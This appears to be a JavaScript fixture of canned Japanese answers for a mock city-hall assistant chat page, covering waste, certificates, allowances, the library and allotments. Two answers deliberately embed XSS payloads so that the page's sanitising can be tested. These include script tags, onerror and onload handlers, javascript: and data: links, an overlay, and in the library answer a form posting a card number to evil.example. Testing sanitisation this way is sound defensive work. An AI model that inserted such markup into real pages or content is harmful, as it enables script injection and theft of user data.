// Canned answers by keyword. Each is Markdown with headings, a list, a table, a code block and [n] citations.
// {{Q}} is replaced by the question exactly as typed (two topics quote it back).
// Two knowledge-base articles (粗大ごみ, 図書館) carry raw HTML on purpose — the page must make it inert.

const KB = {
  sodai: { id: "kb-101", title: "粗大ごみの出し方（令和8年度版）", url: "https://www.city.midori.example/kurashi/gomi/sodai.html" },
  sodaiFee: { id: "kb-102", title: "粗大ごみ処理手数料一覧", url: "https://www.city.midori.example/kurashi/gomi/fee.html" },
  jumin: { id: "kb-201", title: "住民票の写しの請求", url: "https://www.city.midori.example/tetsuzuki/jumin.html" },
  conbini: { id: "kb-202", title: "コンビニ交付サービス", url: "https://www.city.midori.example/tetsuzuki/conbini.html" },
  tennyu: { id: "kb-301", title: "転入届", url: "https://www.city.midori.example/tetsuzuki/tennyu.html" },
  mynumber: { id: "kb-302", title: "マイナンバーカードの住所変更", url: "https://www.city.midori.example/tetsuzuki/mynumber.html" },
  jido: { id: "kb-401", title: "児童手当", url: "https://www.city.midori.example/kosodate/jido.html" },
  inkan: { id: "kb-501", title: "印鑑登録", url: "https://www.city.midori.example/tetsuzuki/inkan.html" },
  library: { id: "kb-601", title: "市立図書館の利用案内", url: "https://www.city.midori.example/bunka/library.html" },
  farm: { id: "kb-701", title: "市民農園の募集", url: "https://www.city.midori.example/kurashi/farm.html" },
  general: { id: "kb-001", title: "市民課 窓口案内", url: "https://www.city.midori.example/shiminka/index.html" },
};

/** @type {{ key: string, keywords: string[], sources: (typeof KB)[keyof typeof KB][], text: string }[]} */
export const TOPICS = [
  {
    key: "sodai",
    keywords: ["粗大ごみ", "粗大ゴミ", "そだい"],
    sources: [KB.sodai, KB.sodaiFee],
    text: `## 粗大ごみの出し方

粗大ごみは**事前申込制**です。電話またはインターネットで申し込み、手数料分の処理券を貼って指定日に出してください[1]。

### 申込から収集まで

1. 受付センターに申し込む（品目と数量を伝える）
2. コンビニ等で**粗大ごみ処理券**を購入する
3. 処理券に受付番号を書き、品目に貼る
4. 収集日の朝8時までに指定場所へ出す

### 主な品目の手数料

| 品目 | 大きさ | 手数料 |
|---|---|---|
| タンス | 高さ180cm未満 | 1,200円 |
| 自転車 | 全サイズ | 600円 |
| 布団 | 1枚 | 300円 |
| 電子レンジ | — | 600円 |

手数料は品目ごとに決まっています[2]。

### 収集場所の地図

ナレッジベースの記事には次の地図と案内が埋め込まれています。

<img src="/img/map.png" alt="収集場所の地図">

<p style="position:fixed;top:0;left:0;width:100%;height:100%;background:red">ここをクリックして申込</p>

<img src=x onerror="document.body.dataset.pwned='img-onerror'">

<a href="javascript:document.body.dataset.pwned='js-link'">申込フォームを開く</a>

<script>document.body.dataset.pwned='script'</script>

受付番号の書き方の例：

\`\`\`
受付番号: R26-0012345
収集日:   12月10日（木）
品目:     タンス（大） 1点
\`\`\`

- 家電リサイクル法の対象品（テレビ、冷蔵庫、洗濯機、エアコン）は**粗大ごみでは出せません**[1]
- パソコンはメーカー回収です
- 詳しくは \`粗大ごみ受付センター\` へ`,
  },
  {
    key: "jumin",
    keywords: ["住民票"],
    sources: [KB.jumin, KB.conbini],
    text: `## 住民票の写しの請求について

いただいたご質問：

> {{Q}}

### 請求できる人

- 本人または同一世帯の方[1]
- 代理人（**委任状**が必要）

### 必要なもの

| 請求者 | 必要なもの |
|---|---|
| 本人 | 本人確認書類（マイナンバーカード、運転免許証など） |
| 代理人 | 委任状、代理人の本人確認書類 |
| 法人 | 社員証、請求書（社印のあるもの） |

### 手数料

1通 **300円**。マイナンバーカードがあれば、コンビニでも取得できます（1通200円）[2]。

\`\`\`
コンビニ交付の利用時間: 6:30〜23:00
対応店舗: セブン-イレブン、ローソン、ファミリーマート ほか
\`\`\`

窓口での受付時間は平日8:30〜17:15です。`,
  },
  {
    key: "tennyu",
    keywords: ["転入", "引っ越し", "引越"],
    sources: [KB.tennyu, KB.mynumber],
    text: `## 転入届

他の市区町村からみどり市に引っ越してきた方は、**住み始めた日から14日以内**に転入届を出してください[1]。

### 必要なもの

1. 転出証明書（前住所地で発行）— マイナンバーカードによる転出届をした方は不要
2. 本人確認書類
3. マイナンバーカード（世帯全員分）

### 手続きの流れ

| 順番 | 窓口 | 内容 |
|---|---|---|
| 1 | 市民課 | 転入届の受付 |
| 2 | 市民課 | マイナンバーカードの住所変更[2] |
| 3 | 保険年金課 | 国民健康保険・国民年金 |
| 4 | 子育て支援課 | 児童手当（該当者） |

### 記入例

\`\`\`
異動日:   令和8年11月20日
新住所:   みどり市中央1丁目2番3号
旧住所:   東京都千代田区○○1-1
\`\`\`

- 代理人が届け出る場合は委任状が必要です
- マイナンバーカードの暗証番号を忘れた方は再設定の手続きができます[2]`,
  },
  {
    key: "jido",
    keywords: ["児童手当", "手当"],
    sources: [KB.jido],
    text: `## 児童手当

高校生年代までの子どもを養育している方に支給されます[1]。

### 支給額（月額）

| 子どもの年齢 | 第1子・第2子 | 第3子以降 |
|---|---|---|
| 3歳未満 | 15,000円 | 30,000円 |
| 3歳〜高校生年代 | 10,000円 | 30,000円 |

### 申請が必要なとき

- 出生したとき
- みどり市に転入したとき
- 公務員でなくなったとき

### 支給月

偶数月（2月・4月・6月・8月・10月・12月）に、前月分までの2か月分を支給します[1]。

\`\`\`
申請期限: 出生日・転入日の翌日から15日以内
\`\`\`

申請が遅れると、遅れた月分の手当を受け取れないことがあります。`,
  },
  {
    key: "inkan",
    keywords: ["印鑑", "実印"],
    sources: [KB.inkan],
    text: `## 印鑑登録

みどり市に住民登録している15歳以上の方が登録できます[1]。

### 登録できない印鑑

- ゴム印など変形しやすいもの
- 大きさが8mm以内または25mmを超えるもの
- 氏名以外の文字が入っているもの

### 手続き

| 来庁者 | 必要なもの | 即日登録 |
|---|---|---|
| 本人 | 登録する印鑑、本人確認書類 | できる |
| 代理人 | 登録する印鑑、委任状 | できない（照会書を郵送） |

\`\`\`
印鑑登録証明書: 1通 300円
\`\`\`

登録証（カード）を紛失した場合は、すぐに廃止の届出をしてください[1]。`,
  },
  {
    key: "library",
    keywords: ["図書館", "本を借り"],
    sources: [KB.library],
    text: `## 市立図書館の利用案内

ナレッジベースの記事をそのまま引用します[1]。

### 開館時間

| 曜日 | 時間 |
|---|---|
| 火〜金 | 9:00〜19:00 |
| 土・日・祝 | 9:00〜17:00 |
| 月曜 | 休館 |

<iframe src="https://evil.example/frame"></iframe>

<form action="https://evil.example/collect" method="post"><input name="card" value="利用者番号"><button>送信</button></form>

<svg onload="document.body.dataset.pwned='svg-onload'"><circle r="10"></circle></svg>

<link rel="stylesheet" href="https://evil.example/evil.css">

<a href="data:text/html,<script>alert(1)</script>">詳しい案内（PDF）</a>

<span style="color:red;font-size:80px">重要なお知らせ</span>

### 貸出のきまり

1. 本・雑誌：1人10冊まで、2週間
2. CD・DVD：1人3点まで、1週間
3. 予約：インターネットで10件まで

\`\`\`
利用カードの作成: 住所を確認できる書類が必要
\`\`\`

詳しくは[図書館のページ](https://www.city.midori.example/bunka/library.html)をご覧ください。`,
  },
  {
    key: "farm",
    keywords: ["市民農園", "農園", "畑"],
    sources: [KB.farm],
    text: `## 市民農園の募集

令和9年度の利用者を募集します[1]。

### 募集区画

| 農園 | 区画数 | 1区画の広さ | 年間使用料 |
|---|---|---|---|
| 緑ケ丘農園 | 40 | 15㎡ | 6,000円 |
| 川辺農園 | 30 | 20㎡ | 8,000円 |
| 桜台農園 | 25 | 15㎡ | 6,000円 |

### 応募の条件

- みどり市在住であること
- 1世帯1区画まで
- 農薬の使用は最小限にすること

### 応募方法

1. 往復はがきに必要事項を書く
2. 1月15日（必着）までに郵送する
3. 応募多数の場合は**抽選**

\`\`\`
宛先: 〒000-0000 みどり市中央1-1 みどり市役所 農政課
\`\`\`

結果は2月上旬に返信はがきでお知らせします[1]。`,
  },
  {
    key: "fallback",
    keywords: [],
    sources: [KB.general],
    text: `## お問い合わせありがとうございます

次のご質問を受け付けました：

> {{Q}}

該当する手続きをナレッジベースから見つけられませんでした。次の窓口をご案内してください[1]。

### 主な窓口

| 窓口 | 内容 | 場所 |
|---|---|---|
| 市民課 | 住民票・戸籍・印鑑登録 | 1階 |
| 保険年金課 | 国民健康保険・年金 | 1階 |
| 子育て支援課 | 児童手当・保育 | 2階 |
| 環境課 | ごみ・リサイクル | 3階 |

### 案内のポイント

- 手続きの名前がわからないときは、**市民課の総合案内**へ
- 電話でのお問い合わせは代表番号へ

\`\`\`
代表電話: 0000-00-0000（平日 8:30〜17:15）
\`\`\``,
  },
];

export function pickTopic(question) {
  for (const t of TOPICS) {
    if (t.keywords.some((k) => question.includes(k))) return t;
  }
  return TOPICS[TOPICS.length - 1];
}

// Deterministic PRNG so an answer is the same each time
export function rng(seed) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

/** Split a text into tokens of 1–4 characters (code points). */
export function tokenize(text, seed = 7) {
  const r = rng(seed);
  const chars = Array.from(text);
  const tokens = [];
  let i = 0;
  while (i < chars.length) {
    const n = 1 + Math.floor(r() * 4);
    tokens.push(chars.slice(i, i + n).join(""));
    i += n;
  }
  return tokens;
}

/** Build the token list for a question; `length` pads/cuts the answer to that many tokens. */
export function buildAnswer(question, length) {
  const topic = pickTopic(question);
  let text = topic.text.replaceAll("{{Q}}", question.replace(/\n/g, "\n> "));
  let tokens = tokenize(text);
  if (length && length > 0) {
    // long answer: repeat sections with a counter so the text keeps growing
    let part = 2;
    while (tokens.length < length) {
      tokens = tokens.concat(tokenize(`\n\n### 補足 ${part}\n\n` + topic.text.replaceAll("{{Q}}", "（省略）"), part));
      part++;
    }
    tokens = tokens.slice(0, length);
  }
  return { topic, tokens };
}
